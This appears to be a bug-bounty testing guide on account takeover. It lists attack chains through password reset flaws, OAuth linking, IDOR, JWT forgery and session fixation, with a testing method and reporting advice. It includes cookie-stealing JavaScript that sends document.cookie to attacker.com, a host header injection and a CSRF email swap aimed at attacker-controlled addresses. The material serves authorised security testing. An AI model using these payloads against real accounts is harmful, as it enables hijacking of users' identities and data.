# Account Takeover (ATO)

## Overview
Account takeover is the end goal of many vulnerability chains. It results in full control of another user's account — access to their data, actions, and identity within the application.

---

## Why It Happens
ATO is rarely a single vulnerability — it's usually a chain. Common enabling vulnerabilities:
- Password reset flaws (token predictability, host header injection, token reuse)
- OAuth misconfigurations
- Session fixation or session token exposure
- XSS → cookie theft
- CSRF → email change
- IDOR on password/email change endpoints
- JWT forgery
- Credential stuffing / weak passwords

---

## Testing Mindset
- Always think: "How do I get from this finding to accessing someone else's account?"
- Every auth-related bug should be evaluated for ATO potential
- ATO chains are the most impactful findings; triage teams escalate them immediately
- Pre-account takeover: attacker registers a user's email before the victim → victim can't register or attacker's session persists

---

## ATO Attack Chains

### Chain 1: Password Reset Token Flaws
See Authentication.md → Password Reset section.
Key attacks:
- Host header injection → token delivered to attacker
- Token doesn't expire / reusable
- Token predictable (timestamp-based)
- Token tied to email parameter that can be swapped

### Chain 2: XSS → Session Cookie Theft
```javascript
// Exfiltrate session cookie
document.location = 'https://attacker.com/steal?c=' + document.cookie;
// or
new Image().src = 'https://attacker.com/steal?c=' + document.cookie;
```
Then use the stolen cookie as your session.

### Chain 3: CSRF → Email Change → Password Reset
1. Victim visits attacker's page
2. CSRF changes victim's email to `attacker@evil.com`
3. Attacker requests password reset to `attacker@evil.com`
4. Attacker resets password, logs in as victim

### Chain 4: OAuth Account Linking Bypass
- OAuth login with `victim@gmail.com`
- If app links accounts by email without verifying OAuth ownership → attacker can link any OAuth account to victim's profile
- See OAuth.md for full detail

### Chain 5: IDOR on Sensitive Action
- IDOR on email/password change endpoint
- `PUT /api/users/1337/email` with victim's ID → change their email to attacker's → reset password

### Chain 6: JWT Forgery
- Forge admin or victim user JWT (see JWT.md)
- Use forged token to authenticate as victim

### Chain 7: Pre-Account Takeover
1. Attacker registers account with victim's email (before victim registers)
2. Attacker's session remains linked to that email
3. Victim tries to register / sign in via OAuth with that email
4. Victim's OAuth account gets linked to attacker's existing account
5. Attacker already has access

### Chain 8: Session Fixation
- Application accepts session IDs from URL parameters
- Attacker sets a known session ID: `https://target.com/login?SESSID=attacker_known_id`
- Victim logs in → session remains the same known ID
- Attacker uses the known session ID to access victim's account

---

## Testing Methodology

### Step 1 — Map All Auth-Related Flows
- Password reset (request + completion)
- Email change (with/without password confirmation)
- Password change
- OAuth login and account linking
- MFA setup/removal
- Session management (logout, session list)

### Step 2 — Test Each for ATO Primitives
For each flow, attempt:
- IDOR: can I trigger the action for another user's ID?
- CSRF: can I force the victim's browser to perform the action?
- Token manipulation: can I predict or reuse auth tokens?
- Step skipping: can I bypass verification steps?
- Parameter manipulation: can I change the target email/phone to mine?

### Step 3 — Pre-Account Takeover Testing
- Find a target's email (LinkedIn, bug bounty profile, public records)
- Register with that email before they do (if the service is new or the email isn't registered)
- Log in with OAuth using that email — does the app merge the accounts?

### Step 4 — Evaluate Impact of Chained Findings
- Never report findings in isolation if they can chain to ATO
- Always attempt the full chain before reporting

---

## Practical Test Cases

- CSRF on email change endpoint → change email to yours, reset password
- Password reset with `Host: attacker.com` → steal token
- IDOR: `POST /api/users/victim_id/change-email` with attacker email
- JWT: change `sub` to victim's user ID
- OAuth: link your Google account to victim's email during OAuth flow
- Pre-registration: register `victim@target.com` via direct signup, then wait for victim to try OAuth login
- Session fixation: does `?session_id=known_value` persist after login?
- MFA removal: can MFA be removed without current MFA code?

---

## Burp Suite Testing

- **Repeater**: replay auth-related requests with modified parameters
- **Collaborator**: catch stolen tokens (Host header injection, XSS callbacks)
- **CSRF PoC generator**: for email change CSRF

---

## Chaining Opportunities

ATO is the destination, not the starting point. It chains FROM:
- XSS, CSRF, IDOR, JWT, OAuth, Password Reset, Session Fixation, Mass Assignment

---

## Reporting Notes

- **Impact**: complete account takeover — highest severity
- **Evidence**: demonstrate full access to victim account (profile data, ability to perform actions, access private data)
- **PoC**: step-by-step reproduction; use your own test accounts — never use real victims
- **Severity**: P1 for all confirmed ATO paths
